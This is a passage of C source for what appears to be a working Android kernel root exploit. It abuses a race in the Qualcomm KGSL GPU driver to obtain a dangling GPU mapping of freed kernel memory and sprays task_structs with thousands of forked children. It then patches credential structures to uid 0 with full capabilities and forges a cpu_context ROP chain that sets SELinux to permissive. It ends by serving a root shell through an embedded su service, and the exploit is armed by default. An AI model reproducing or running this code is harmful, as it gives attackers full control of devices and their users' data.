						dup2(p[1], 2); close(p[1]);
						execl("/system/bin/sh", "sh", "-i", (char *)NULL);
						execl("/system/bin/sh", "sh", (char *)NULL);
						_exit(127);
					}
					if (sh > 0) {
						close(p[1]);
						/* Relay sh's stderr, suppressing only the two startup
						 * warning lines. mksh writes "sh: ..." warnings and
						 * newline-less PS1s to the same fd. Hold the first 3
						 * bytes of each line: if they spell "sh:" drop the
						 * whole line; otherwise flush them and stream the rest
						 * live. This keeps native PS1/cd/vars/history intact. */
						char line[512]; int ln = 0, drop = 0, held = 0;
						char ch; ssize_t n;
						while ((n = read(p[0], &ch, 1)) == 1) {
							if (drop) {
								if (ch == '\n') { drop = 0; ln = 0; held = 0; }
								continue;
							}
							if (!held) {
								if (ln < 511) line[ln++] = ch;
								line[ln] = 0;
								if (ln == 3) {
									held = 1;
									if (!strncmp(line, "sh:", 3)) {
										drop = 1; ln = 0; held = 0; continue;
									}
									(void)write(1, line, 3);   /* not a warning */
								}
								continue;
							}
							(void)write(1, &ch, 1);
							if (ch == '\n') { ln = 0; held = 0; }
						}
						waitpid(sh, NULL, 0);
						close(p[0]);
						_exit(0);
					}
					close(p[0]); close(p[1]);
				}
				/* fallback if pipe failed */
				execl("/system/bin/sh", "sh", "-i", (char *)NULL);
				execl("/system/bin/sh", "sh", (char *)NULL);
			}
			free(cmd);
			_exit(127);
		}
		close(c);
		while (waitpid(-1, NULL, WNOHANG) > 0) { }
	}
	close(ls);
}

/* su client lives in su.c; linked into this single binary. */
extern int su_main(int argc, char **argv);

int main(int argc, char **argv)
{
	setbuf(stdout, NULL);
	/* Multi-call: invoked as `su` (symlink/name) or `<bin> su ...` runs the
	 * client; direct invocation runs the exploit. */
	const char *base = strrchr(argv[0] ? argv[0] : "", '/');
	base = base ? base + 1 : (argv[0] ? argv[0] : "");
	if (!strcmp(base, "su") || (argc >= 2 && !strcmp(argv[1], "su")))
		return su_main(argc, argv);
	printf("uid=%d\n", getuid());
	/* pin racer to CPU 1 */
	CPU_ZERO(&g_race_mask); CPU_SET(1, &g_race_mask); g_race_cpu = 1;

	int fd = -1; uint64_t uaf_gpu = 0;
	int ok = -1, stale = 0;
	/* Sweep the delay across the racer ioctl window like fracture.  The
	 * window varies a lot with system load (measured 20us..650us on this
	 * device), so scale the delay by the last observed ioctl duration
	 * instead of hard-coding a table. */
	int nr = 40, last_us = 0, tries_per_delay = 3;
	/* Low-delay backstop: the measured residence time is scheduler-
	 * dependent and can read ~20us when the racer is preempted early, in
	 * which case a purely measured sweep never covers the real window. */
	static const int sweep_us[] = { 0, 5, 10, 20, 30, 45, 60, 80, 110, 150,
	                                200, 260, 330, 410, 500, 600, 720, 860,
	                                1000, 1200, 1500, 1800, 2200, 2600 };
	/* Winning the race is only half of it: the dangling window exists only
	 * when arm_lpae_unmap also bails at a zeroed PTE, which is a separate
	 * probabilistic event. A round with stale==1 has effectively no window,
	 * so keep racing until a substantial one shows up (successful runs
	 * measured 149..336). */
	for (int round = 0; round < nr && stale < 50; round++) {
		int delay;
		if (last_us > 150)
			delay = (int)((long long)last_us * round / (nr - 1));
		else
			delay = sweep_us[round % (int)(sizeof sweep_us / sizeof sweep_us[0])];
		if (delay > 100000) delay = 100000;
		printf("=== round %d (delay=%dus last=%dus) ===\n", round, delay, last_us);
		ok = -1;
		for (int t = 0; t < tries_per_delay; t++) {
			ok = race_once(&fd, &uaf_gpu, delay, &last_us);
			if (ok == 0) break;
		}
		if (ok != 0) { usleep(120000); continue; }
		g_fd = fd;
		if (setup_gpu() != 0) {
			close(fd); fd = -1; g_fd = -1; usleep(120000); continue;
		}
		/* Winning the race is NOT the same as forming the dangling window;
		 * verify before spending the fork spray on it. */
		int zero = 0, other = 0, first_stale = -1, last_stale = -1;
		stale = 0;
		for (uint64_t off = 0; off < UAF_SIZE; off += 0x40000) {
			uint32_t v[4];
			if (gpu_read4(uaf_gpu + off, v) != 0) continue;
			if (v[0] == 0xA1B2C3D4u + (uint32_t)(off >> 12)) {
				stale++;
				if (first_stale < 0) first_stale = (int)(off >> 12);
				last_stale = (int)(off >> 12);
			} else if (v[0] == 0) zero++;
			else { other++; if (other <= 6) printf("  odd +%#llx: %08x\n", (unsigned long long)off, v[0]); }
		}
		printf("pre-spray: stale=%d zero=%d other=%d first=%d last=%d\n",
		       stale, zero, other, first_stale, last_stale);
		if (stale >= 50) break;
		printf("[-] window too small (stale=%d < 50) -> next round\n", stale);
		if (g_dst_vma) { munmap(g_dst_vma, g_dst_ms); g_dst_vma = NULL; }
		if (g_ib_vma)  { munmap(g_ib_vma, g_ib_ms); g_ib_vma = NULL; }
		close(fd); fd = -1; g_fd = -1;
		usleep(120000);
	}
	if (ok != 0 || stale < 50) { printf("RESULT: no-dangling (stale=%d)\n", stale); return 2; }

	/* fracture ordering: drain the KGSL pool first, then fork so the new
	 * task_struct slab pages are taken from the pages we just freed. */
	size_t pressure = 2200UL * 1024 * 1024;   /* safe default; override with KF_PRESSURE_MB */
	if (getenv("KF_PRESSURE_MB")) pressure = (size_t)atol(getenv("KF_PRESSURE_MB")) << 20;
	/* Cap against MemAvailable so the fork burst cannot trigger the OOM
	 * killer (which reboots the device and loses the window). 65% follows
	 * fracture's 60% and leaves room for 4096+ children plus the fragment
	 * mapping. Each child costs a task_struct and a kernel stack. */
	size_t av = avail_bytes();
	size_t cap = av * 65 / 100;
	if (cap && pressure > cap) {
		printf("[*] pressure capped %zu -> %zu MiB (MemAvailable %zu MiB)\n",
		       pressure >> 20, cap >> 20, av >> 20);
		pressure = cap;
	}
	/* Fragment first, then press: pressure alone still leaves clean runs
	 * the slab prefers, which is why an otherwise idle device never
	 * recycles the dangling window. */
	size_t frag = 128UL * 1024 * 1024;     /* safe default; override with KF_FRAG_MB */
	if (getenv("KF_FRAG_MB")) frag = (size_t)atol(getenv("KF_FRAG_MB")) << 20;
	fragment_buddy(frag);
	apply_kgsl_pressure(pressure);
	/* lmi needs the pressure HELD across the fork (unlike fracture's default
	 * on Xperia): while plenty of buddy memory is free the task_struct slabs
	 * claim brand new pages and never touch the dangling window. Only under
	 * pressure does the allocator reclaim the freed pages we mapped. */

	int kids = 4096;   /* safe default; override with KF_KIDS */
	if (getenv("KF_KIDS")) kids = atoi(getenv("KF_KIDS"));
	printf("\n--- spraying %d children ---\n", kids);
	pid_t me = getpid();
	int forked = 0;
	for (int i = 0; i < kids; i++) {
		pid_t p = fork();
		if (p == 0) {
			prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0);
			if (getppid() != me) _exit(127);
			char name[16];
			snprintf(name, sizeof name, "A%07d", getpid());
			prctl(PR_SET_NAME, name, 0, 0, 0);
			/* A few children watch their own uid so we can observe the
			 * credential patch done by the parent through the dangling
			 * GPU mapping. The rest just park to supply task_structs. */
			/* Park immediately (not usleep-polling): a task that is
			 * genuinely switched out keeps _text+0x8248 in
			 * thread.cpu_context.pc, which is what the hijack needs and
			 * what the probe below looks for. Polling also drives the
			 * device load into the hundreds. */
			signal(SIGUSR1, sigh);
			/* Poll for root: whichever child's cred we patch through the
			 * dangling mapping should notice uid==0 and prove real access
			 * (SELinux is already permissive from the hijack). */
			for (int spin = 0; spin < 2000; spin++) {
				if (getuid() == 0) break;
				usleep(100000);
			}
			if (getuid() == 0) {
				printf("\n[CHILD %d] uid=%d euid=%d -> ROOT\n",
				       getpid(), getuid(), geteuid());
				fflush(stdout);
				/* Wait for the parent's SELinux hijack to flip the system
				 * permissive before serving clients. */
				for (int w = 0; w < 200; w++) {
					int ef = open("/sys/fs/selinux/enforce", O_RDONLY);
					if (ef >= 0) { char b[8] = { 0 }; read(ef, b, 7); close(ef);
					               if (b[0] == '0') break; }
					usleep(100000);
				}
				int f = open("/data/misc/wifi", O_RDONLY);
				printf("[CHILD %d] open(/data/misc/wifi)=%d errno=%d\n",
				       getpid(), f, f < 0 ? errno : 0);
				if (f >= 0) close(f);
				fflush(stdout);
				/* Host the C/S su service. Only one root child wins the
				 * abstract-socket bind; the rest fall through to park. */
				su_server_loop();
			}
			pause(); _exit(0);
		}
		if (p < 0) { printf("  fork stopped at %d (errno=%d)\n", i, errno); break; }
		if (g_kid_count < MAX_KIDS) g_kids[g_kid_count++] = p;
		forked++;
	}
	printf("  forked %d children (tracked %d)\n", forked, g_kid_count);
	usleep(300000);
	release_kgsl_pressure();

	/* Re-scan the dangling window. A task_struct lives at a 0xec0 stride in
	 * its slab, so its comm lands at (k*0xec0 + 0x7e8) & 0xfff with period
	 * 64 for a 4 KiB page. Scanning only the page-aligned offset (the first
	 * version) misses every misaligned instance. */
	printf("\n--- post-spray scan (page %llu..%llu, 64 stride cands/page) ---\n",
	       SCAN_FIRST_PG, SCAN_LAST_PG);
	int changed = 0, tsk_hits = 0, name_hits = 0, pid_hits = 0, stale_hits = 0;
	for (uint64_t pg = SCAN_FIRST_PG; pg < SCAN_LAST_PG; pg++) {
		uint64_t base = uaf_gpu + pg * 4096;
		uint32_t cands[64][2];
		if (gpu_read_cands(base, cands) != 0) continue;
		/* page counts as "changed" if any candidate is non-zero and not
		 * the stale pattern we wrote before FREE */
		for (int k = 0; k < 64; k++) {
			if (cands[k][0] == 0) continue;
			uint32_t cand = ((uint32_t)k * TASK_STRIDE + TASK_COMM_OFF) & 0xfffu;
			uint32_t pat = 0xA1B2C3D4u + (uint32_t)((base + cand) >> 12);
			if (cands[k][0] == pat) continue;
			changed++; break;
		}
		for (int k = 0; k < 64; k++) {
			uint32_t cand = ((uint32_t)k * TASK_STRIDE + TASK_COMM_OFF) & 0xfffu;
			uint32_t *cw = cands[k];
			if ((cw[0] & 0xFF) != 'A') continue;
			name_hits++;
			pid_t kid = 0;
			if (!parse_kid_name(cw, &kid)) continue;
			/* task_struct start; may sit in the previous page when
			 * cand < TASK_COMM_OFF, which is fine for address math. */
			uint64_t tbase = base + cand - TASK_COMM_OFF;
			if (tbase < uaf_gpu + 4096) continue;
			/* The comm string carries the pid, so it is the primary
			 * identity. Prefer one of our own children, but a stale
			 * task_struct from an earlier run is still perfectly usable
			 * for the cred alias scan -- the mechanism does not care
			 * whose credential page we end up patching. */
			int mine = is_our_kid(kid);
			uint32_t pids[4] = { 0 };
			gpu_read4(tbase + TASK_PID_OFF, pids);
			int pid_ok = (pids[0] > 1 && pids[0] < 0x400000 && pids[0] == pids[1]);
			if (!mine) {
				if (!pid_ok) continue;
				stale_hits++;
			} else {
				pid_hits++;
			}
			tsk_hits++;
			/* Confirm the +8 shift by locating cred: a shell child must
			 * have all 8 ids (uid..fsgid) == 2000. */
			uint64_t rc = 0, cred = 0;
			gpu_read64(tbase + TASK_REAL_CRED_OFF, &rc);
			gpu_read64(tbase + TASK_CRED_OFF, &cred);
			uint32_t idall[12] = { 0 };
			int ids_ok = 0, ids_at = -1;
			if (cred) {
				gpu_read4(cred + 0x00, &idall[0]);
				gpu_read4(cred + 0x10, &idall[4]);
				gpu_read4(cred + 0x20, &idall[8]);
				/* locate the uid..fsgid run: eight consecutive 2000s */
				for (int o = 0; o + 8 <= 12; o++) {
					int all = 1;
					for (int j = 0; j < 8; j++)
						if (idall[o + j] != 2000) { all = 0; break; }
					if (all) { ids_ok = 1; ids_at = o; break; }
				}
			}
			/* The cred page is outside the dangling window, so ids_ok is
			 * expected to be 0 here. Prefer a task that is genuinely
			 * switched out (lr holds _text+0x8248): only those have a
			 * usable thread.cpu_context for the hijack. */
			uint64_t clr = 0, csp = 0;
			gpu_read64(tbase + TASK_CPU_LR_OFF, &clr);
			gpu_read64(tbase + TASK_CPU_SP_OFF, &csp);
			int switched_out = ((clr & 0xfffu) == 0x248u && (clr >> 48) == 0xffffu);
			if (g_win_pid < 0 && cred && switched_out) {
				g_win_base = tbase; g_win_cred = cred; g_win_pid = (int)kid;
				g_win_lr = clr; g_win_sp = csp;
				printf("[*] picked task pid=%d base=%#llx cred=%#llx lr=%#llx sp=%#llx\n",
				       (int)kid, (unsigned long long)tbase,
				       (unsigned long long)cred,
				       (unsigned long long)clr, (unsigned long long)csp);
			}
			if (tsk_hits <= 6)
				printf("  pg=%llu k=%d A%07d pid=%u cred=%#llx ids_ok=%d at=%d\n"
				       "    cred[0..11]= %u %u %u %u | %u %u %u %u | %u %u %u %u\n",
				       (unsigned long long)pg, k, (int)kid, pids[0],
				       (unsigned long long)cred, ids_ok, ids_at,
				       idall[0], idall[1], idall[2], idall[3],
				       idall[4], idall[5], idall[6], idall[7],
				       idall[8], idall[9], idall[10], idall[11]);
			/* One-time probe for thread.cpu_context: a switched-out task
			 * always holds _text+0x8248 in cpu_context.pc, so its low
			 * 12 bits are 0x248. pc sits at cpu_context+0x58. */
			/* A task_struct is only useful for the hijack when the task is
			 * switched out, so its cpu_context.pc = _text+0x8248 (low 12
			 * bits 0x248). Probe every candidate until one matches. */
			if (g_ctx_probed < 31) {
				g_ctx_probed++;
				/* cpu_switch_to does "add x8, x0, #0xd60" then saves
				 * x19..x28, fp, sp and finally x30 (lr) at +0xdc0.
				 * So cpu_context=0xd60 and lr/pc=0xdc0; the earlier
				 * probe stopped at 0xc80 and missed it entirely. */
				for (int o = 0xd60; o < 0xe00; o += 8) {
					uint64_t v = 0;
					if (gpu_read64(tbase + o, &v) != 0) continue;
					if (!v) continue;
					if ((v & 0xfffu) == 0x248u && (v >> 48) == 0xffffu) {
						printf("    *** pid=%d lr@task+%#x = %#llx => cpu_context=%#x\n",
						       (int)kid, o, (unsigned long long)v, o - 0x60);
						g_ctx_off = (int)(o - 0x60);
					}
				}
			}
		}
	}
	printf("post-spray: changed=%d names=%d ours=%d stale=%d task_like=%d\n",
	       changed, name_hits, pid_hits, stale_hits, tsk_hits);
	/* if the window got reused but no task_struct showed up, show what the
	 * occupying slab actually looks like */
	if (tsk_hits == 0 && changed > 100) {
		printf("  [diag] changed pages but no task_struct; dumping samples\n");
		int shown = 0;
		for (uint64_t pg = SCAN_FIRST_PG; pg < SCAN_LAST_PG && shown < 4; pg++) {
			uint64_t base = uaf_gpu + pg * 4096;
			uint32_t cands2[64][2];
			if (gpu_read_cands(base, cands2) != 0) continue;
			int any_changed = 0;
			for (int k = 0; k < 64; k++) {
				uint32_t cand = ((uint32_t)k * TASK_STRIDE + TASK_COMM_OFF) & 0xfffu;
				uint32_t pat = 0xA1B2C3D4u + (uint32_t)((base + cand) >> 12);
				if (cands2[k][0] != 0 && cands2[k][0] != pat) { any_changed = 1; break; }
			}
			if (!any_changed) continue;
			uint32_t head[8] = { 0 };
			gpu_read4(base, head);
			gpu_read4(base + 0x10, &head[4]);
			printf("    pg=%llu: %08x %08x %08x %08x %08x %08x %08x %08x\n",
			       (unsigned long long)pg,
			       head[0], head[1], head[2], head[3],
			       head[4], head[5], head[6], head[7]);
			shown++;
		}
	}

	/* ---- cred alias scan ----
	 * task->cred points into a page that is NOT inside the dangling window,
	 * so dereferencing it through the GPU returns zeros. But the dangling
	 * pages are recycled slab pages, so one of them may now hold a cred
	 * copy at the SAME in-page offset as the one we saw. Look for the cred
	 * signature there: small usage, then eight consecutive ids == 2000. */
	int cred_aliases = 0;
	uint64_t aliases[16];
	if (g_win_cred) {
		uint32_t coff = (uint32_t)(g_win_cred & 0xfffu);
		printf("\n--- cred alias scan (task->cred=%#llx in-page off=%#x, 25 slots) ---\n",
		       (unsigned long long)g_win_cred, coff);
		for (uint64_t pg = SCAN_FIRST_PG; pg < SCAN_LAST_PG && cred_aliases < 8; pg++) {
			uint64_t base = uaf_gpu + pg * 4096;
			uint32_t slots[25][4];
			if (gpu_read_cred_slots(base, coff, slots) != 0) continue;
			for (int k = 0; k < 25; k++) {
				uint32_t *w = slots[k];
				if (w[0] > 0x1000u) continue;              /* usage */
				if (w[1] != 2000 || w[2] != 2000 || w[3] != 2000) continue;
				uint32_t c = (coff + (uint32_t)k * 0xA8u) & 0xfffu;
				uint64_t alias = base + c;
				uint32_t w1[4] = { 0 }, w2[4] = { 0 };
				if (gpu_read4(alias + 0x10, w1) != 0) continue;
				if (w1[0] != 2000 || w1[1] != 2000 || w1[2] != 2000 || w1[3] != 2000) continue;
				if (gpu_read4(alias + 0x20, w2) != 0) continue;
				if (w2[0] != 2000) continue;
				if (cred_aliases < 16) aliases[cred_aliases] = alias;
				cred_aliases++;
				printf("  ALIAS pg=%llu k=%d usage=%u securebits=%u alias=%#llx\n",
				       (unsigned long long)pg, k, w[0], w2[1],
				       (unsigned long long)alias);
				if (cred_aliases >= 8) break;
			}
		}
		printf("cred aliases found: %d\n", cred_aliases);
		int patched = 0;
		for (int a = 0; a < cred_aliases && a < 16; a++) {
			uint32_t zeros[8] = { 0 };
			if (gpu_write_words(aliases[a] + 0x04, zeros, 8) != 0) continue;
			/* uid=0 alone is not enough: without CAP_DAC_READ_SEARCH a
			 * root-uid process still gets EACCES on root/system files.
			 * Set cap_inheritable..cap_ambient (0x28..0x50) full. */
			uint32_t capfull[10];
			for (int i = 0; i < 10; i++) capfull[i] = 0xFFFFFFFFu;
			gpu_write_words(aliases[a] + 0x28, capfull, 10);
			uint32_t c1[4] = { 0 }, c2[4] = { 0 };
			gpu_read4(aliases[a] + 0x04, c1);
			gpu_read4(aliases[a] + 0x14, c2);
			int ok = (c1[0] == 0 && c1[1] == 0 && c2[2] == 0 && c2[3] == 0);
			if (ok) patched++;
			printf("  patch %#llx -> %u %u %u %u | %u %u %u %u %s\n",
			       (unsigned long long)aliases[a], c1[0], c1[1], c1[2], c1[3],
			       c2[0], c2[1], c2[2], c2[3], ok ? "OK" : "FAIL");
		}
		printf("RESULT: %s (%d/%d aliases patched)\n",
		       patched ? "CRED-PATCHED" : "PATCH-FAILED", patched, cred_aliases);
	}
	/* ---- SELinux hijack: forged thread.cpu_context ----
	 *   gear 1 = str w20,[x19]; ldp x20,x19,[sp,#0x10];
	 *            ldp x29,x30,[sp],#0x20; ret          (off 0x3f1d54)
	 *   gear 2 = mov sp,x29; ldp x20,x19,[sp,#0x10];
	 *            ldp x29,x30,[sp],#0x20; ret          (off 0x117bb0)
	 * chain lives in fpsimd (task+0xde0); cpu_context at task+0xd60. */
	if (g_win_pid > 0 && g_win_lr) {
		/* The cred alias scan takes ~100s; the target task may have been
		 * scheduled since we snapshotted it. Re-read lr/sp so we only
		 * hijack a task that is genuinely switched out right now. */
		uint64_t clr2 = 0, csp2 = 0;
		gpu_read64(g_win_base + TASK_CPU_LR_OFF, &clr2);
		gpu_read64(g_win_base + TASK_CPU_SP_OFF, &csp2);
		if ((clr2 & 0xfffu) == 0x248u && (clr2 >> 48) == 0xffffu) {
			g_win_lr = clr2;
			g_win_sp = csp2;
			printf("  refreshed lr=%#llx sp=%#llx\n",
			       (unsigned long long)clr2, (unsigned long long)csp2);
		} else {
			printf("  [-] target no longer switched out (lr=%#llx), skip hijack\n",
			       (unsigned long long)clr2);
			return 0;
		}
		uint64_t text = g_win_lr - 0x8248ULL;
		/* gadget 1 is "str w20, [x19, #0x1c]" (it has a +0x1c immediate,
		 * NOT zero offset), so x19 must point 0x1c BEFORE selinux_state
		 * or we clobber the tail of the struct (the ss pointer) and
		 * crash. */
		uint64_t selinux_va = text + 0x3B39000ULL;
		uint64_t state = selinux_va - 0x1CULL;
		uint64_t store_gadget = text + 0x3F1D54ULL;
		uint64_t switch_return = text + 0x117BB0ULL;
		/* The chain must be addressed with a KERNEL VA (cpu_context.sp is
		 * consumed by the CPU, not the GPU). Take the task_struct's own
		 * kernel address from task->group_leader. */
		uint64_t gl = 0;
		gpu_read64(g_win_base + TASK_GROUP_LEADER_OFF, &gl);
		int gl_ok = ((gl >> 48) == 0xffffULL) && ((gl & 7ULL) == 0);
		/* Two distinct addresses: the GPU writes the chain via its own VA,
		 * the CPU consumes cpu_context.sp as a KERNEL VA. */
		uint64_t chain_gva = g_win_base + 0xDE0ULL;
		uint64_t chain_kva = gl_ok ? (gl + 0xDE0ULL) : 0;
		printf("\n--- SELinux hijack ---\n");
		printf("  text=%#llx state=%#llx gadget=%#llx swret=%#llx\n",
		       (unsigned long long)text, (unsigned long long)state,
		       (unsigned long long)store_gadget,
		       (unsigned long long)switch_return);
		printf("  group_leader=%#llx (task kva) ok=%d chain_kva=%#llx\n",
		       (unsigned long long)gl, gl_ok, (unsigned long long)chain_kva);
		if (!gl_ok) {
			printf("  [-] group_leader not a kernel VA, refusing to arm\n");
			return 0;
		}
		uint32_t chain[8] = {
			(uint32_t)g_win_sp, (uint32_t)(g_win_sp >> 32),
			(uint32_t)switch_return, (uint32_t)(switch_return >> 32),
			0, 0, 0, 0,
		};
		int trigger = 1;   /* armed by default; set KF_TRIGGER=0 to dry-run */
		if (getenv("KF_TRIGGER")) trigger = atoi(getenv("KF_TRIGGER"));
		if (!trigger) {
			printf("  [dry-run] cpu_context NOT written; set KF_TRIGGER=1 to arm\n");
			printf("  would write chain[0]=saved_sp=%#llx chain[1]=swret=%#llx\n",
			       (unsigned long long)g_win_sp,
			       (unsigned long long)switch_return);
			printf("  would set x19=%#llx x20=0x01000000 sp=%#llx pc=%#llx\n",
			       (unsigned long long)state, (unsigned long long)chain_kva,
			       (unsigned long long)store_gadget);
		} else if (gpu_write_words(chain_gva, chain, 8) != 0) {
			printf("  chain write failed errno=%d\n", errno);
		} else {
			uint32_t ctx[26] = { 0 };
			ctx[0] = (uint32_t)state; ctx[1] = (uint32_t)(state >> 32);
			ctx[2] = 0x01000000u; ctx[3] = 0;
			ctx[22] = (uint32_t)chain_kva; ctx[23] = (uint32_t)(chain_kva >> 32);
			ctx[24] = (uint32_t)store_gadget;
			ctx[25] = (uint32_t)(store_gadget >> 32);
			if (gpu_write_words(g_win_base + 0xD60, ctx, 26) != 0) {
				printf("  cpu_context write failed errno=%d\n", errno);
			} else {
				printf("  armed; waking pid=%d\n", g_win_pid);
				usleep(10000);
				kill(g_win_pid, SIGUSR1);
				usleep(400000);
				int ef = open("/sys/fs/selinux/enforce", O_RDONLY);
				if (ef >= 0) {
					char buf[8] = { 0 };
					read(ef, buf, 7);
					close(ef);
					printf("  enforce='%s' -> %s\n", buf,
					       buf[0] == '0' ? "*** PERMISSIVE ***" : "still enforcing");
				} else {
					printf("  cannot read enforce errno=%d\n", errno);
				}
			}
		}
	} else {
		printf("\n[-] no switched-out task captured (win_pid=%d lr=%#llx)\n",
		       g_win_pid, (unsigned long long)g_win_lr);
	}

	printf("RESULT: %s\n", tsk_hits > 0 ? "TASK-STRUCT-READ" :
	       (changed > 0 ? "READ-KERNEL-DATA" : "only-zeros"));
	return 0;
}
